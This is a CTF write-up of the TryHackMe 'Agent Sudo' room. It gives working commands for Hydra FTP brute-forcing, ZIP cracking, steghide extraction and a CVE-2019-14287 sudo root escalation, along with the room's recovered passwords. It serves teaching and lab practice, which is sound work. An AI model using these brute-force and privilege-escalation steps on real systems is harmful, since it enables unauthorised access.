# TryHackMe — Agent Sudo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B39E32996DF8D625`
> Repository: Aymwvn/CTF-Writeups
> Original path: misc/thm_agent-sudo/README.md
> Source: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_agent-sudo/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** medium

## Description

🎯 This is a full multi-stage box, structured exactly around the room's 5 official tasks. Every answer below is marked Confirmed (I have a screenshot proving it) or Not captured (I know the concept but didn't screenshot that exact step) — being honest about gaps makes this reference more useful than pretending every box was checked.

## Concept

Reproduce the documented solution for TryHackMe — Agent Sudo and recover the flag.

## Objective

Reproduce the documented solution for TryHackMe — Agent Sudo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 12/12 snippets parsed; none executed.

## Indicators

- HTTP Header Manipulation · Hydra (Online Brute-Force) · FTP Enumeration · binwalk (File Carving) · zip2john + John the Ripper · steghide (Steganography Extraction) · OSINT / Revers

## Tools

nmap, curl, file, binwalk, steghide, john, hydra, cyberchef, autopsy

## Phases

### analysis: Finding the hidden page via a User-Agent trick

Standard recon would normally start with nmap to find open ports (21/FTP, 22/SSH, 80/HTTP is the typical spread for a box like this). Visiting the web service directly with curl revealed something unusual: What's happening here: the -A "R" flag sets the User-Agent header — normally this just identifies what browser/tool is making the request (Chrome, Firefox, curl, etc.), but this server is checking it for something else entirely. The response is a custom HTML page addressed to "agents," explici

```bash
curl -A "R" -L {target_ip}
```

**Expected:** revealed something unusual: What's happening here: the -A "R" flag sets the User-Agent header — normally this just identifies what browser/tool is making the request (Chrome, Firefox, curl, etc.

### analysis: Step 1 — Brute-forcing the FTP login with Hydra

Why Hydra here and not John: Hydra is built for online, live-service brute-forcing (FTP, SSH, HTTP login forms, etc.) — it actually connects and tries each credential pair against the running service in real time. John the Ripper, by contrast, cracks offline hashes you already have in hand. Since we only had a username (chris) and needed to test live logins against a running FTP server, Hydra is the right tool for the job. Result: login: chris password:

```bash
hydra -l chris -P /usr/share/wordlists/rockyou.txt {target_ip} ftp
```

### analysis: Step 2 — Logging into FTP and grabbing the files

Three files pulled down: To_agentJ.txt, cute-alien.jpg, cutie.png.

```bash
ftp ftp://chris:crystal@{target_ip}
ftp> ls -la
ftp> mget *
```

### analysis: Step 3 — Finding a hidden archive inside an image with `binwalk`

What binwalk does: it scans a file for the signature bytes of other embedded file types — since file formats have recognizable "magic bytes" at fixed offsets, binwalk can spot a ZIP archive's signature sitting *inside* what looks like an ordinary PNG. This is a classic steganography/file-smuggling technique: a PNG viewer only reads until it's satisfied it has a valid image, completely ignoring extra bytes appended after the actual image data ends. Result: an encrypted ZIP archive (To_agentR.txt

```bash
binwalk cutie.png
```

### analysis: Step 3 — Finding a hidden archive inside an image with `binwalk` (command 2)

What binwalk does: it scans a file for the signature bytes of other embedded file types — since file formats have recognizable "magic bytes" at fixed offsets, binwalk can spot a ZIP archive's signature sitting *inside* what looks like an ordinary PNG. This is a classic steganography/file-smuggling technique: a PNG viewer only reads until it's satisfied it has a valid image, completely ignoring extra bytes appended after the actual image data ends. Result: an encrypted ZIP archive (To_agentR.txt

```bash
binwalk -e cutie.png
cd _cutie.png.extracted
ls
```

### analysis: Step 4 — Cracking the ZIP password

Cracked: alien — fitting, given the "cute-alien" and UFO theming of the whole room.

```bash
zip2john 8702.zip > zip.hash
john zip.hash
```

### analysis: Step 4 — Cracking the ZIP password (command 2)

Cracked: alien — fitting, given the "cute-alien" and UFO theming of the whole room.

```bash
7z e 8702.zip
# Enter password:
```

### analysis: Step 5 — Steganography on the second image

The other downloaded file, cute-alien.jpg, turned out to hide data using steghide (a different steganography technique than the binwalk-appended-ZIP trick — steghide embeds data *within* the image's own pixel/compression data, not just appended after it). Why the same password worked twice: reusing alien (originally cracked for the ZIP) as the steghide passphrase makes sense narratively — the room is testing whether you notice a discovered password might be reused elsewhere, which is also a *ver

```bash
steghide info cute-alien.jpg
steghide extract -sf cute-alien.jpg
# Enter passphrase: alien
cat message.txt
```

**Expected:** revealed: the SSH login password is hackerrules!, signed by "chris," addressed to "james," and mentioning to "ask agent R" about the odd password choice.

### analysis: Logging in over SSH

User flag:  Also present in the home directory: Alien_autospy.jpg — worth investigating further.

```bash
ssh james@{target_ip}
# password:
```

### analysis: Logging in over SSH (command 2)

User flag:  Also present in the home directory: Alien_autospy.jpg — worth investigating further.

```bash
ls
cat user_flag.txt
```

### analysis: Checking what James can run as another user

Result: Reading this sudoers entry: it says James can run /bin/bash as any user except root (!root explicitly excludes root). At first glance this looks like a safe restriction — but it's actually a well-documented vulnerability.

```bash
sudo -l
```

**Expected:** User james may run the following commands on agent-sudo:
    (ALL, !root) /bin/bash

### analysis: The vulnerability — CVE-2019-14287

This exact (ALL, !root) configuration is vulnerable to CVE-2019-14287, a sudo bug where specifying a user ID of -1 or 4294967295 (which is -1 wrapped around as an unsigned 32-bit integer, i.e. 0xffffffff) tricks older vulnerable versions of sudo into running the command as root anyway — because sudo's internal check for "is this the root user" was comparing against UID 0 specifically, and a UID that wraps around to -1 slips past that check while still being resolved to root's actual privileges b

```bash
sudo -u#$((0xffffffff)) /bin/bash
```

**Expected:** root@agent-sudo:~# whoami
root

## Lessons Learned

- Not every "protection" is a real security control. The User-Agent gate is trivially bypassable — it's a narrative gate, not a technical one — but it's a good reminder that HTTP headers are entirely client-controlled and should never be trusted as an actual access control mechanism in real applicatio
- binwalk and steghide solve genuinely different hiding techniques. Appending a ZIP after a PNG's real data (binwalk's target) and embedding data within the image's own compression/pixel data (steghide's target) are both "steganography" broadly, but require completely different detection and extractio
- Password reuse is realistic, not just a CTF shortcut. The ZIP password and steghide passphrase being identical mirrors one of the most common real-world findings in actual penetration tests.
- sudo -l should always be one of the first privilege escalation checks. Seeing an explicit (ALL, !root) restriction isn't automatically safe — it's worth checking known CVEs against the exact sudo version and configuration pattern before assuming a restriction is airtight.
- CVE-2019-14287 is a great lesson in "the fix wasn't as complete as it looked." The !root exclusion *looks* like it should work, but the underlying UID-comparison logic had a gap — a good reminder that security controls need to be tested against edge cases (like negative/wrapped integers), not just t
- Reverse image search is a legitimate OSINT skill, not just a fun detour — verifying image origin and authenticity comes up in real investigative and forensic work.

## Source

- Repository: `Aymwvn/CTF-Writeups`
- Path: `misc/thm_agent-sudo/README.md`
- Commit: `ab5c7caad986ebdfcc99c1677aea89f82f12d053`
- URL: https://github.com/Aymwvn/CTF-Writeups/blob/ab5c7caad986ebdfcc99c1677aea89f82f12d053/misc/thm_agent-sudo/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
